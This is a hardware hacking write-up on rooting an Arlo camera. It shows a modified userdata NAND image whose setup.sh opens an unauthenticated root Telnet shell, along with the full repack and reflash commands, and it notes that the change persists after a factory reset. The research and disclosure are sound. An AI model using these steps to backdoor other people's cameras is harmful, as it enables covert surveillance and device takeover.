# Getting the root shell

## Linux init.d Scripts

Okay, so far we learned that the ARLO camera does a lot of integrity checks. The root filesystem is mounted read-only, and its contents are verified by dm-verity. Hence, we cannot change anything there. But every device has to store something at some point, whether that is logs or user data. So we must also verify that this is done securely.

During every boot, the scripts inside `init.d` are run. In this case, the following scripts are started:

| Script         | What it does                                                                                |
| -------------- | ------------------------------------------------------------------------------------------- |
| `S10udev`      | Starts udev and populates `/dev` with device nodes.                                         |
| `S11syslog`    | Starts the system logger.                                                                   |
| `S20linkmount` | Creates `/dev/block/by-name/*` links and handles mount setup.                               |
| `S20urandom`   | Seeds the random number generator.                                                          |
| `S50usbdevice` | Sets up USB gadget functions; on this boot, it exits because no USB config file is present. |
| `S51appinit`   | Starts the vendor application path: `RkLunch.sh` → `app.sh`.                                |

Let's take a deeper look into the `S51appinit` startup script, as it handles how the camera's application starts.

```
#!/bin/sh
[ -f /etc/profile.d/RkEnv.sh ] && source /etc/profile.d/RkEnv.sh
case $1 in
        start)
                sh /oem/usr/bin/RkLunch.sh
                ;;
        stop)
                sh /oem/usr/bin/RkLunch-stop.sh
                ;;
        *)
                exit 1
                ;;
esac
```

We can see that this script checks whether `/etc/profile.d/RkEnv.sh` is present, sources it, and then runs either `/oem/usr/bin/RkLunch.sh` or `/oem/usr/bin/RkLunch-stop.sh`.

In our case, `/etc/profile.d/RkEnv.sh` is present. Hence, `/oem/usr/bin/RkLunch.sh` launches during every boot:

```
post_chk()
{
	# if ko exist, install ko first
	default_ko_dir=/ko
	if [ -f "/oem/usr/ko/insmod_ko.sh" ];then
		default_ko_dir=/oem/usr/ko
	fi
	if [ -f "$default_ko_dir/insmod_ko.sh" ];then
		sh $default_ko_dir/insmod_ko.sh
	fi

	source /home/script/app.sh
}

post_chk

```

This program launches a `post_chk()` function, which sources `/home/script/app.sh`. This script contains the following code snippet:

```
#!/bin/sh

# mount resource and userdata
/oem/usr/bin/mount_data.sh &

cnt=0
while [ $cnt -lt 20 ]; do
    cnt=$((cnt + 1))
    if mount | grep -w userdata && [ -w /userdata ]; then
        break
    fi

    usleep 100000
done
...
...
exten_setup_script="/userdata/setup.sh"
if [ -f $exten_setup_script ]; then
    /userdata/setup.sh
fi
```

The camera runs `mount_data.sh` and checks whether an "extended setup script" is present. If it is, the camera executes it. There is no integrity check or other precondition. Note that the script is loaded from the `/userdata` folder.

After reviewing the `mount_data.sh` script, we find the mount command:

```
mount -t $part_fstype $vol_dev $vol_path
```

Hence, the script mounts `/userdata` as RW rather than RO. The captured boot log confirms this:

```
[    8.840808] UBIFS (ubi8:1): UBIFS: mounted UBI device 8, volume 1, name "userdata"
[    8.840816] UBIFS (ubi8:1): LEB size: 126976 bytes (124 KiB), min./max. I/O unit sizes: 2048 bytes/2048 bytes
[    8.840827] UBIFS (ubi8:1): FS size: 141324288 bytes (134 MiB, 1113 LEBs), journal size 7110656 bytes (6 MiB, 56 LEBs)
[    8.840834] UBIFS (ubi8:1): reserved for root: 4952683 bytes (4836 KiB)
[    8.840844] UBIFS (ubi8:1): media format: w5/r0 (latest is w5/r0), UUID D0A6C88E-C1D1-406D-993C-93569DF53FBE, small LPT model
/dev/ubi8_1 on /userdata type ubifs (rw,relatime,assert=read-only,ubi=8,vol=1)
```

This means that the camera runs a `setup.sh` script on every boot from a partition called `userdata`, which is mounted read-write.

To summarize:

1. The file `/home/script/app.sh` gets executed on every boot.
2. `app.sh` runs `mount_data.sh`, which mounts the userdata UBI volume at /userdata as read-write.
3. It checks whether `/userdata/setup.sh` exists and executes it without further checks.

So I guess the plan is clear now. If we can somehow write a `setup.sh` file to the userdata volume, we can be sure it gets executed and gives us arbitrary command execution.

## How to exploit this

I investigated whether any functionality could be abused remotely to write an arbitrary `setup.sh` file to `userdata`, such as changing log names or Wi-Fi settings. But I could not find a vulnerability like this. The only exploitation path I found requires physical access to reflash the NAND.

So here are the steps to flash an altered userdata volume, which includes a `setup.sh` script of our choice.

### 1) Extract the userdata volume from the dump

First, carve out the UBI partition containing the resource and userdata volumes from the NAND dump:

```
──(kali㉿kali)-[~/Desktop/HardBreak/ARLO]
└─$ dd if=dump_clean.bin of=m8.bin bs=131072 skip=640 count=1400 status=none

```

Extract both UBI volumes directly from m8.bin. For this we use the tool [ubidump.py](https://raw.githubusercontent.com/nlitsme/ubidump/master/ubidump.py):

<pre><code>└─$ sudo python3 ubidump.py --savedir tree --preserve m8.bin 
==> m8.bin &#x3C;==
2 named volumes found, 3 physical volumes, blocksize=0x20000
== volume b'resource' ==
using committed master [2:0xe800], cmt=78, sq=1679
saved 3 files
<strong>== volume b'userdata' ==
</strong>using committed master [2:0x16000], cmt=1705, sq=6438385
saved 28 files

</code></pre>

The extraction produces the following directory structure:

```
┌──(kali㉿kali)-[~/Desktop/HardBreak/ARLO/tree]
└─$ tree .                                
├── resource
│   └── models
│       ├── arlo_objdet_rv1103b.rknn
│       └── version
└── userdata
    ├── arlo
    │   ├── arlogw.db
    │   ├── arlogw.db-shm
    │   └── arlogw.db-wal
    ├── logs
    │   ├── bak
    │   │   └── system-log_V1_0.cold-reboot
    │   ├── system-log_V1_0.0.1
        ....
    └── odm

```

### 2) Add our payload files to the image

Next, we can write our payload files to the userdata volume. Here, we include a simple `setup.sh` script that enables UART again and stops regular UART output by stopping `getty`. We also start `telnetd` and use `-l /userdata/rlogin.sh` to start `rlogin.sh` once a user connects to the Telnet port. _Note: Only open telnet in a trusted network and delete the scripts after testing, as this is an unauthenticated way into your camera._

```
└─$ sudo tee tree/userdata/setup.sh >/dev/null <<'EOF'
#!/bin/sh
/usr/bin/uart.sh start
killall -STOP getty 2>/dev/null
telnetd -l /userdata/rlogin.sh -p 23 &
exit 0
EOF
```

Next, we also have to create `rlogin.sh`, which runs once a user connects through Telnet:

```
└─$ sudo tee tree/userdata/rlogin.sh >/dev/null <<'EOF'
#!/bin/sh
exec /bin/sh -i
EOF
```

Here, we instruct it to start `/bin/sh` interactively. This gives a connecting Telnet client an interactive shell without authentication. In the last step, we have to set the correct permissions so the scripts are executable.

```
└─$ sudo chown 0:0 tree/userdata/setup.sh tree/userdata/rlogin.sh
└─$ sudo chmod 0755 tree/userdata/setup.sh tree/userdata/rlogin.sh
```

### 3) Rebuilding the data UBI image

After changing the userdata filesystem, we need to repack everything before flashing it back to the memory chip in the last step.

First, we need to inspect the old UBI image to understand exactly how it is structured.

```
└─$ ubireader_display_info m8.bin
UBI File
---------------------
        Min I/O: 2048
        LEB Size: 126976
        PEB Size: 131072
        Total Block Count: 1400
        Data Block Count: 146
        Layout Block Count: 2
        Internal Volume Block Count: 0
        Unknown Block Count: 1252
        First UBI PEB Number: 0

        Image: 1052303159
        ---------------------
                Image Sequence Num: 1052303159
                Volume Name:resource
                Volume Name:userdata
                PEB Range: 0 - 1399

                Volume: resource
                ---------------------
                        Vol ID: 0
                        Name: resource
                        Block Count: 40

                        Volume Record
                        ---------------------
                                alignment: 1
                                crc: '0xe4437569'
                                data_pad: 0
                                errors: ''
                                flags: 0
                                name: 'resource'
                                name_len: 8
                                padding: '\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00'
                                rec_index: 0
                                reserved_pebs: 232
                                upd_marker: 0
                                vol_type: 'dynamic'


                Volume: userdata
                ---------------------
                        Vol ID: 1
                        Name: userdata
                        Block Count: 106

                        Volume Record
                        ---------------------
                                alignment: 1
                                crc: '0xd60b631c'
                                data_pad: 0
                                errors: ''
                                flags: 0
                                name: 'userdata'
                                name_len: 8
                                padding: '\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00'
                                rec_index: 1
                                reserved_pebs: 1124
                                upd_marker: 0
                                vol_type: 'dynamic'
```

The relevant information is:

```
 Min I/O: 2048 — smallest NAND write unit
 LEB Size: 126976 — logical erase block size
 PEB Size: 131072 — physical erase block size
 Total Block Count: 1400 — erase blocks in partition
 Vol ID: 0 / 1 — volume identifiers
 Name: resource / userdata — volume names
 vol_type: 'dynamic' — writable volume type
 reserved_pebs: 232 — resource volume's reserved blocks
 reserved_pebs: 1124 — userdata volume's reserved blocks
```

Next, we can rebuild the UBIFS images for `userdata` and `resource` with these commands:

```
┌──(kali㉿kali)-[~/Desktop/HardBreak/ARLO]
└─$ sudo mkfs.ubifs -r tree/userdata -m 2048 -e 126976 -c 1124 -x none -o userdata.ubifs
                                                                                                                                                                                                               
┌──(kali㉿kali)-[~/Desktop/HardBreak/ARLO]
└─$ sudo mkfs.ubifs -r tree/resource -m 2048 -e 126976 -c  232 -x none -o resource.ubifs
```

Next, we create a UBI INI file to repack everything correctly. The `vol_size` values are calculated using `reserved_pebs` \* `LEB Size`, respectively:

```
cat > ubinize.ini <<EOF
[resource]
mode=ubi
image=$PWD/resource.ubifs
vol_id=0
vol_type=dynamic
vol_name=resource
vol_size=29458432

[userdata]
mode=ubi
image=$PWD/userdata.ubifs
vol_id=1
vol_type=dynamic
vol_name=userdata
vol_size=142721024
EOF
```

In the final step, we can use the following command to repack the final `data.ubi` image, which we can then reflash to the memory chip:

```
ubinize -o data.ubi -p 131072 -m 2048 -s 2048 -O 2048 ubinize.ini
```

<figure><img src="../../.gitbook/assets/image (107).png" alt=""><figcaption></figcaption></figure>

### 4) Reflashing the NAND memory

To reflash the memory chip, we use the `snand.py` script again, which I also used to dump the firmware. Note: Your memory layout may differ, so make sure to recalculate the values to match your exact NAND layout. Also make sure you backed up the erased partition in case something goes wrong and you need to go back to the original state.

First, we need to erase the data partition's memory region so no data is left behind.

<figure><img src="../../.gitbook/assets/image (113).png" alt=""><figcaption></figcaption></figure>

Next, we can write the `data.ubi` image to the memory region:

<figure><img src="../../.gitbook/assets/image (114).png" alt=""><figcaption></figcaption></figure>

Lastly, we verify that the write completed and no data was written incorrectly:

<figure><img src="../../.gitbook/assets/image (115).png" alt=""><figcaption></figcaption></figure>

Great! The script worked, and the userdata volume was overwritten with our modified image, which includes `setup.sh`.

## Moment of truth

At this point, we have overwritten the camera's userdata volume with our `setup.sh`. This should enable the Telnet port and give us root access to the camera... in theory.

When I do things like this and think everything should work in theory, there is always this little voice asking: Have you really thought about everything? Will it actually work?\
There is only one way to find out: Turn the camera back on!<br>

The camera boots up and everything looks fine: the blue LED is on, the motors initialize, and I even see the camera back in the ARLO Secure app. So one thing is clear: the firmware change did not interrupt the boot process. No integrity checks were triggered, and the boot was not stopped. GOOD SIGN!

The camera also got its IP address again, so let's see: is the Telnet port really open now? Let's run:

```
telnet 192.168.178.155 (the local IP of the camera in my network)
```

<figure><img src="../../.gitbook/assets/image (112).png" alt=""><figcaption><p>Root shell on the camera</p></figcaption></figure>

And BOOM, it worked! We got the shell and are logged in as root on the camera, with access to all files. As I have already analyzed the firmware offline, there is not much new to show. But now it would be possible to add new apps to `/userdata` and give the camera new functionality — or for attackers to implement a backdoor.

At this point, I was very curious whether my shell would still be there after a factory reset. So I deleted the camera from my ARLO Secure app and followed the manual:

1. Press and hold the Pairing Button on the camera for about 15 seconds.
2. Make sure the camera LED rapidly blinks amber after 15 seconds, then release the button.
3. Follow the instructions below to remove your camera from the Arlo Secure App and then re-add it to your Arlo system.

Then I ran the whole setup process again and added the camera back to my account. And voilà: as soon as the camera had access to my Wi-Fi, I could again log in through the open Telnet service as root.

This means that the userdata volume was never completely wiped! I analyzed the factory-reset process and found these two TL\_cleandir calls:

<figure><img src="../../.gitbook/assets/image (116).png" alt=""><figcaption><p>Ghidra factory reset analysis</p></figcaption></figure>

```
 TL_cleandir("/userdata/odm")    
 TL_cleandir("/userdata/arlo") 
```

This means that only the contents of `/userdata/odm` and `/userdata/arlo` are deleted during a factory reset. As our `setup.sh` is located at the root of `/userdata`, it will never get deleted during a factory reset. An attacker who backdoors a camera before reselling it can therefore retain persistent code execution, even after the buyer performs a factory reset. The Telnet payload demonstrated here would only be reachable from a network that can access the camera; remote access over the Internet would require an additional outbound or otherwise remotely reachable payload.&#x20;

Firmware 6.0.25, released for the VMC3073 in November 2026, appears to address this method through the following changes:

* `app.sh` no longer executes `/userdata/setup.sh`. The execution block was commented out and a note was added: **`# NOTE: this is a security risk`**&#x20;
* The `/userdata` mount went from `rw` to `rw,noexec,nosuid,nodev,assert=panic`&#x20;
* The userspace startup sequence changed: `RkLunch.sh, rcS, S51appinit, post_chk` are all deleted
* The `telnetd` symlink was removed
* Factory reset now rebuilds the entire volume, so files at the root of `/userdata` don't survive&#x20;

Arlo apparently noticed the security risk and addressed it. Good job! Firmware 6.0.25 therefore prevents the specific method described in this article.

## Conclusion

This attack requires physical access, so it is not a remote camera takeover, which significantly reduces its criticality. But it is not just theoretical either: I got root, and my modification survived a factory reset. An attacker with access to a camera, before it reaches its next owner, could install a persistent backdoor that remains after the new owner resets the device. My demonstration only opened a Telnet shell on the local network, but a different payload could provide remote access or intercept the video feed.

There is also a more usefull side to having this level of access. The unmodified camera had no open ports in my scan and could only be accessed through Arlo’s cloud services. A persistent root shell and the ability to add applications to `/userdata` give advanced users a starting point for creating their own way of using the camera. For example, enabling RTSP could provide local access to the camera feed without an Arlo subscription, although I did not implement that as part of this research.
